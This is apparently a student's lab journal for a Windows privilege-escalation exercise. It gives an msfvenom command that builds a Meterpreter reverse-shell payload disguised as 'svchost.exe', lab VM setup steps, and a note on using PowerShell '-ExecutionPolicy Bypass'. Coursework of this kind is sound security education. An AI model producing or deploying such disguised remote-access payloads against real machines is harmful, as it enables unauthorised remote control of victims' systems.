# Task exploitation


##Creating malicious payload (which is a malicious file -executable, web script, etc.) and listener


# Creating a RAT

Objective: Create a RAT disguised as a normal executable.



msfvenom+ -p windows/meterpreter/reverse_tcp LHOST=10.0.17.67 LPORT=4444-f exe > svchost.exe

<img width="805" height="127" alt="image" src="https://github.com/user-attachments/assets/c8c3a781-5572-44b1-9c11-d8f9aaecc529" />


# Setting up the vulnerable VM

* Download the winlocalpriv_excalation.zip file on Canvas, the password is password.

* Unzip the file and run an elevated powershell prompt (run as admin) and continue to run:

`.\Setup-Lab.ps1 -BenignServicePath “./benign-service/benign-service.exe” -ExploitPayloadPath "exploit-payload/exploit-payload.exe" -LabUser "champuser"1




**# Tech journal submission**

1. Document the bypass method

The bypass method i used was `-ExecutionPolicy Bypass` along with the regular lines. The bypass command does not turn off security for the whole computer, but only applies to the script ran with that command.

<img width="958" height="98" alt="image" src="https://github.com/user-attachments/assets/fc41054a-d713-4465-8766-082d7b91826b" />


